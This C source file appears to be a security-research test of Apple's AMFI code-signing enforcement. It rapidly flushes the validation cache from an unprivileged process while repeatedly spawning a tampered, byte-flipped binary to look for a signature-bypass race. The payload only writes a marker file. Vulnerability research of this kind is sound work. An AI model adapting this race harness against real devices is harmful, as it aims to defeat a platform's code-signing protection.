/*
 * amfi_flush_race.c — Test AMFI flushAllValidations race window
 *
 * AMFI sel 4 (flushAllValidations) succeeds from unprivileged and flushes
 * the code signing validation cache. This test measures:
 *
 * 1. Can we execute a modified binary during the flush window?
 * 2. How long does the re-validation take?
 * 3. Does flush affect already-loaded code or only new executions?
 *
 * Strategy:
 *   - Thread A: Rapid-fires AMFI sel 4 (flush)
 *   - Thread B: Attempts to exec a binary that was modified after signing
 *   - Monitor: Checks if the modified binary ever runs successfully
 *
 * SAFETY: Does NOT call sel 11/16 (TXM panic). Only sel 4 (confirmed safe).
 *
 * Build: clang -g -O2 -framework IOKit -framework CoreFoundation \
 *        -lpthread -o amfi_flush_race amfi_flush_race.c
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <pthread.h>
#include <spawn.h>
#include <signal.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <mach/mach.h>
#include <IOKit/IOKitLib.h>

#define TEST_BINARY "/tmp/amfi_race_test"
#define TEST_BINARY_MOD "/tmp/amfi_race_test_mod"
#define MARKER_FILE "/tmp/amfi_race_success"

static volatile int running = 1;
static volatile uint64_t flush_count = 0;
static volatile uint64_t exec_count = 0;
static volatile uint64_t exec_success = 0;
static volatile uint64_t exec_killed = 0;
static io_connect_t amfi_conn = 0;

static void sigint_handler(int sig) { (void)sig; running = 0; }

/* Open AMFI UserClient */
static io_connect_t open_amfi(void) {
    io_service_t svc = IOServiceGetMatchingService(
        kIOMainPortDefault,
        IOServiceMatching("AppleMobileFileIntegrity"));
    if (!svc) { fprintf(stderr, "AMFI service not found\n"); return 0; }

    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        fprintf(stderr, "AMFI open failed: 0x%x\n", kr);
        return 0;
    }
    return conn;
}

/* Create a simple test binary that writes a marker file */
static int create_test_binary(void) {
    /* Write a tiny C program, compile it */
    const char *src =
        "#include <stdio.h>\n"
        "#include <unistd.h>\n"
        "int main() {\n"
        "    FILE *f = fopen(\"" MARKER_FILE "\", \"w\");\n"
        "    if (f) { fprintf(f, \"EXECUTED pid=%d\\n\", getpid()); fclose(f); }\n"
        "    return 42;\n"
        "}\n";

    FILE *f = fopen("/tmp/amfi_race_test.c", "w");
    if (!f) return -1;
    fputs(src, f);
    fclose(f);

    /* Compile — this produces a validly signed binary (ad-hoc) */
    int ret = system("clang -o " TEST_BINARY " /tmp/amfi_race_test.c 2>/dev/null");
    if (ret != 0) {
        fprintf(stderr, "Failed to compile test binary\n");
        return -1;
    }

    /* Copy and modify: flip a byte in the binary to invalidate signature */
    ret = system("cp " TEST_BINARY " " TEST_BINARY_MOD);
    if (ret != 0) return -1;

    /* Read the binary, flip a non-critical byte */
    FILE *bin = fopen(TEST_BINARY_MOD, "r+b");
    if (!bin) return -1;

    /* Seek past Mach-O header to code section, flip a byte */
    fseek(bin, 0, SEEK_END);
    long size = ftell(bin);

    /* Flip a byte near the end (in the code, not the header) */
    if (size > 256) {
        fseek(bin, size - 100, SEEK_SET);
        uint8_t byte;
        fread(&byte, 1, 1, bin);
        byte ^= 0x01;
        fseek(bin, size - 100, SEEK_SET);
        fwrite(&byte, 1, 1, bin);
    }
    fclose(bin);

    chmod(TEST_BINARY_MOD, 0755);

    printf("Test binary created: %s (%ld bytes)\n", TEST_BINARY, size);
    printf("Modified binary:     %s (1 byte flipped)\n", TEST_BINARY_MOD);
    return 0;
}

/* Thread A: Rapid-fire AMFI flush */
static void *flush_thread(void *arg) {
    (void)arg;
    while (running) {
        kern_return_t kr = IOConnectCallMethod(amfi_conn, 4,
            NULL, 0, NULL, 0, NULL, NULL, NULL, NULL);
        if (kr == KERN_SUCCESS) {
            flush_count++;
        }
        /* No sleep — maximum flush rate */
    }
    return NULL;
}

/* Thread B: Try to execute the modified binary during flush window */
static void *exec_thread(void *arg) {
    (void)arg;

    while (running) {
        /* Remove marker file */
        unlink(MARKER_FILE);

        /* Try to exec the modified (invalid signature) binary */
        pid_t pid;
        char *argv[] = {TEST_BINARY_MOD, NULL};
        char *envp[] = {NULL};

        int ret = posix_spawn(&pid, TEST_BINARY_MOD, NULL, NULL, argv, envp);
        exec_count++;

        if (ret == 0) {
            int status;
            waitpid(pid, &status, 0);

            if (WIFEXITED(status)) {
                exec_success++;
                if (WEXITSTATUS(status) == 42) {
                    /* The modified binary actually ran! */
                    printf("\n[!!!] MODIFIED BINARY EXECUTED! exit=%d flush=%llu exec=%llu\n",
                           WEXITSTATUS(status), flush_count, exec_count);

                    /* Check for marker file */
                    struct stat st;
                    if (stat(MARKER_FILE, &st) == 0) {
                        printf("[!!!] MARKER FILE EXISTS — code signing bypassed!\n");
                    }
                }
            } else if (WIFSIGNALED(status)) {
                exec_killed++;
                /* SIGKILL = AMFI killed it (expected for invalid signature) */
            }
        }

        /* Small delay to avoid overwhelming the system */
        usleep(100);
    }
    return NULL;
}

/* Test 1: Measure flush timing */
static void test_flush_timing(void) {
    printf("\n=== Test 1: Flush Timing ===\n");

    struct timespec start, end;
    int N = 10000;

    clock_gettime(CLOCK_MONOTONIC, &start);
    for (int i = 0; i < N; i++) {
        IOConnectCallMethod(amfi_conn, 4, NULL, 0, NULL, 0, NULL, NULL, NULL, NULL);
    }
    clock_gettime(CLOCK_MONOTONIC, &end);

    double elapsed = (end.tv_sec - start.tv_sec) + (end.tv_nsec - start.tv_nsec) / 1e9;
    printf("  %d flushes in %.3fs (%.0f/sec, %.1fus each)\n",
           N, elapsed, N / elapsed, (elapsed / N) * 1e6);
}

/* Test 2: Does flush affect already-loaded code? */
static void test_flush_loaded_code(void) {
    printf("\n=== Test 2: Flush vs Already-Loaded Code ===\n");

    /* Execute the valid binary first */
    unlink(MARKER_FILE);
    int ret = system(TEST_BINARY " 2>/dev/null");
    struct stat st;
    int before = stat(MARKER_FILE, &st) == 0;
    printf("  Valid binary before flush: %s (exit=%d)\n",
           before ? "executed" : "blocked", WEXITSTATUS(ret));

    /* Flush */
    IOConnectCallMethod(amfi_conn, 4, NULL, 0, NULL, 0, NULL, NULL, NULL, NULL);

    /* Execute again */
    unlink(MARKER_FILE);
    ret = system(TEST_BINARY " 2>/dev/null");
    int after = stat(MARKER_FILE, &st) == 0;
    printf("  Valid binary after flush:  %s (exit=%d)\n",
           after ? "executed" : "blocked", WEXITSTATUS(ret));

    /* Try modified binary without race */
    unlink(MARKER_FILE);
    ret = system(TEST_BINARY_MOD " 2>/dev/null");
    int mod = stat(MARKER_FILE, &st) == 0;
    printf("  Modified binary (no race): %s (exit=%d)\n",
           mod ? "EXECUTED (!)" : "blocked (expected)", WEXITSTATUS(ret));
}

/* Test 3: Race condition — flush + exec simultaneously */
static void test_race(int duration_sec) {
    printf("\n=== Test 3: Race Condition (%ds) ===\n", duration_sec);
    printf("  Thread A: rapid AMFI flush (sel 4)\n");
    printf("  Thread B: exec modified binary\n\n");

    flush_count = 0;
    exec_count = 0;
    exec_success = 0;
    exec_killed = 0;

    pthread_t t_flush, t_exec;
    pthread_create(&t_flush, NULL, flush_thread, NULL);
    pthread_create(&t_exec, NULL, exec_thread, NULL);

    for (int i = 0; i < duration_sec && running; i++) {
        sleep(1);
        printf("  [%d/%d] flushes=%llu execs=%llu success=%llu killed=%llu\n",
               i + 1, duration_sec, flush_count, exec_count,
               exec_success, exec_killed);
    }

    running = 0;
    pthread_join(t_flush, NULL);
    pthread_join(t_exec, NULL);

    printf("\n  Final: %llu flushes, %llu exec attempts, %llu spawned, %llu killed\n",
           flush_count, exec_count, exec_success, exec_killed);

    if (exec_success > exec_killed) {
        printf("  [!] More successes than kills — investigate!\n");
    } else {
        printf("  No race window detected — AMFI re-validates synchronously.\n");
    }
}

int main(int argc, char **argv) {
    int race_duration = 10; /* seconds */
    if (argc > 1) race_duration = atoi(argv[1]);

    printf("AMFI Flush Race Tester\n");
    printf("======================\n");
    printf("PID: %d, UID: %d\n\n", getpid(), getuid());

    signal(SIGINT, sigint_handler);

    /* Open AMFI */
    amfi_conn = open_amfi();
    if (!amfi_conn) return 1;
    printf("AMFI connection: 0x%x\n", amfi_conn);

    /* Create test binaries */
    if (create_test_binary() != 0) {
        fprintf(stderr, "Failed to create test binaries\n");
        return 1;
    }

    /* Run tests */
    test_flush_timing();
    test_flush_loaded_code();
    test_race(race_duration);

    /* Cleanup */
    IOServiceClose(amfi_conn);
    unlink("/tmp/amfi_race_test.c");
    unlink(TEST_BINARY);
    unlink(TEST_BINARY_MOD);
    unlink(MARKER_FILE);

    return 0;
}
